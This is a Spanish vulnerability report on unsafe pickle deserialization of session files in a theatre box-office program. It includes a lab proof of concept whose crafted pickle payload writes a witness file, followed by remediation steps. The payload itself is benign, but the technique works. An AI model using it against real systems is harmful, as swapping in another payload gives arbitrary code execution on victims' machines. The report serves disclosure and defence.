# Ejecución remota de código por deserialización insegura con `pickle.loads` en archivos de sesión (`rondador/sesion.py`) — Taquilla Rondador

## Resumen

El programa de taquilla `rondador-taquilla` (versión `2.4.0`) incumple la regla *«Abrir un archivo de sesión solo carga una reserva. Si trae otra cosa, se rechaza y no pasa nada»* porque deserializa el cuerpo de los archivos `.sesion` con `pickle.loads(cuerpo)` en `rondador/sesion.py` (función `restaurar`, línea 32).

Aunque `restaurar()` comprueba primero el tamaño (`TAMANO_MAXIMO`), la cabecera `RONDADOR 2\n`, una suma SHA-256 sin clave secreta (líneas 28–29) y finalmente valida la estructura del diccionario mediante `revisar(datos)` (línea 35), **la validación con `revisar()` ocurre después de `pickle.loads(cuerpo)`**. Dado que el formato `pickle` de Python ejecuta código arbitrario durante la deserialización (a través del método `__reduce__`), un atacante puede entregar un archivo `.sesion` con SHA-256 válido cuyo payload ejecute código en el computador de la taquilla en el mismo instante en que la cajera lo abre, incluso aunque la aplicación termine mostrando `El archivo no tiene una reserva`.

---

## Pasos para reproducir

### 1. Ubicación exacta del fallo en el código fuente

- **`rondador/sesion.py`, función `_envolver(datos)` (líneas 12–14):**
  ```python
  cuerpo = pickle.dumps(datos, protocol=4)
  return CABECERA + hashlib.sha256(cuerpo).hexdigest().encode("ascii") + b"\n" + cuerpo
  ```
- **`rondador/sesion.py`, función `restaurar(contenido: bytes)` (líneas 22–35):**
  - **Líneas 28–29:** verifica `hashlib.sha256(cuerpo)` sin clave secreta (cualquier atacante puede calcular el SHA-256 de un `pickle` malicioso).
  - **Línea 32:** `datos = pickle.loads(cuerpo)` — deserializa datos no confiables antes de validar el esquema.
  - **Línea 35:** `return revisar(datos)` — rechaza el objeto después de que `__reduce__` ya se ejecutó.

### 2. Contraste explícito y prueba de concepto inofensiva en laboratorio

Ejecutando en un directorio temporal desde `rondador-taquilla/`:

```bash
T="$(mktemp -d)"
python3 -m rondador iniciar --lab "$T/taquilla"

# 1) Comportamiento normal con una reserva legítima
python3 -m rondador reservar --funcion F-12 --sillas C4,C5 --nombre "Colegio La Caña" --archivo "$T/grupo.sesion"
python3 -m rondador abrir --lab "$T/taquilla" --archivo "$T/grupo.sesion"

# 2) Crear un archivo .sesion con un objeto pickle inofensivo que escribe un archivo testigo
python3 -c "
import hashlib, pathlib, pickle
class Testigo:
    def __reduce__(self):
        return (pathlib.Path('$T/testigo.txt').write_text, ('Ejecucion durante pickle.loads en Taquilla Rondador\n', 'utf-8'))
cuerpo = pickle.dumps(Testigo(), protocol=4)
suma = hashlib.sha256(cuerpo).hexdigest().encode('ascii')
open('$T/malicioso.sesion', 'wb').write(b'RONDADOR 2\n' + suma + b'\n' + cuerpo)
"

# 3) Abrir el archivo malicioso: el programa lo rechaza, pero el testigo ya fue creado
python3 -m rondador abrir --lab "$T/taquilla" --archivo "$T/malicioso.sesion" || true
cat "$T/testigo.txt"
```

**Salida observada:**

```text
Lista: /tmp/oacp-1000/d8077c61/run-HdzFrH/tmp.sWzJcRFbBn/taquilla
Guardada: /tmp/oacp-1000/d8077c61/run-HdzFrH/tmp.sWzJcRFbBn/grupo.sesion
=== Abrir reserva valida ===
Colegio La Caña · F-12 · 2 sillas: C4, C5
Por pagar: 30000
=== Abrir malicioso.sesion ===
rondador: El archivo no tiene una reserva
=== Contenido de /tmp/oacp-1000/d8077c61/run-HdzFrH/tmp.sWzJcRFbBn/testigo.txt ===
Ejecucion durante pickle.loads en Taquilla Rondador
```

Esto reproduce exactamente lo ocurrido en octubre: la cajera vio `El archivo no tiene una reserva`, pero el código ya se había ejecutado en el equipo de la taquilla.

---

## Impacto

- **Ejecución de código arbitrario (RCE) en el computador de la taquilla:** cualquier persona externa que entregue un archivo `.sesion` (por memoria USB o correo) puede ejecutar programas arbitrarios con los privilegios del usuario de la taquilla, instalar persistencia, exfiltrar la cartelera/ventas o comprometer la red local del teatro.
- **Evasión silenciosa:** el mensaje `El archivo no tiene una reserva` hace que la cajera crea que el archivo fue rechazado sin consecuencias.

---

## Remediación sugerida

### Corrección de la causa raíz

1. **Reemplazar `pickle` por un formato de datos seguro (JSON) en `rondador/sesion.py`:**
   - En `guardar()` / `_envolver()`, serializar el diccionario de la reserva exclusivamente con `json.dumps(..., ensure_ascii=False).encode("utf-8")` (nunca `pickle`).
   - En `restaurar()`, reemplazar `pickle.loads(cuerpo)` (línea 32) por `json.loads(cuerpo.decode("utf-8"))` y mantener `revisar(datos)` para validar esquema y tipos. `json.loads` únicamente construye tipos primitivos (`dict`, `list`, `str`, `int`, `float`, `bool`, `None`) y no instancia clases ni ejecuta código.

### Controles adicionales de defensa en profundidad

2. **Autenticar los archivos de sesión con HMAC o firma digital** (si la página web del teatro es la única que debe emitirlos) en lugar de un SHA-256 sin clave.
3. **Verificación de regresión con pruebas unitarias:**
   Añadir en `tests/test_sesion.py` una prueba que construya un payload `pickle` con `__reduce__` (intentando escribir un archivo testigo en el directorio temporal), lo envuelva con la cabecera y SHA-256, y verifique que `restaurar()` lanza `ReservaInvalida` **sin** crear el archivo testigo; ejecutar además:
   ```bash
   python3 -m unittest -v
   ```
   Confirmando que las **8 pruebas existentes** (incluida `test_ida_y_vuelta` y `test_vender_ocupa_las_sillas`) y la nueva prueba de seguridad pasan sin errores.

---

## Referencias

- **CWE-502:** *Deserialization of Untrusted Data*
- **OWASP Top 10 (A08:2021):** *Software and Data Integrity Failures*
